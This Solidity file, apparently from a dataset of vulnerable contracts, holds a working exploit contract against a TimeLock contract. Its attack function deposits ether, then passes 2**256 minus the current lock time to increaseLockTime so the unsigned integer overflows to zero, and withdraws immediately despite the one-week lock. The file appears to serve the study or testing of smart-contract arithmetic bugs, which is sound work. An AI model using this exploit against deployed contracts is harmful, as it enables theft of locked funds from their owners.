pragma solidity ^0.4.24;
import "../dataset/arithmetic/timelock.sol";

contract TimeLockAttacker {
    TimeLock public target;

    constructor(address _target) public {
        target = TimeLock(_target);
    }

    function attack() public payable {
        // Deposit funds, which sets lockTime = now + 1 weeks
        target.deposit.value(msg.value)();

        // Current lockTime for this contract
        uint current = target.lockTime(address(this));

        // Overflow lockTime back to 0 so that now > lockTime passes immediately.
        // We need _secondsToIncrease such that current + x wraps to 0.
        uint toAdd = 0 - current; // 2**256 - current
        target.increaseLockTime(toAdd);

        // Now lockTime == 0, withdraw immediately despite the 1 week lock.
        target.withdraw();
    }

    function () public payable {}
}
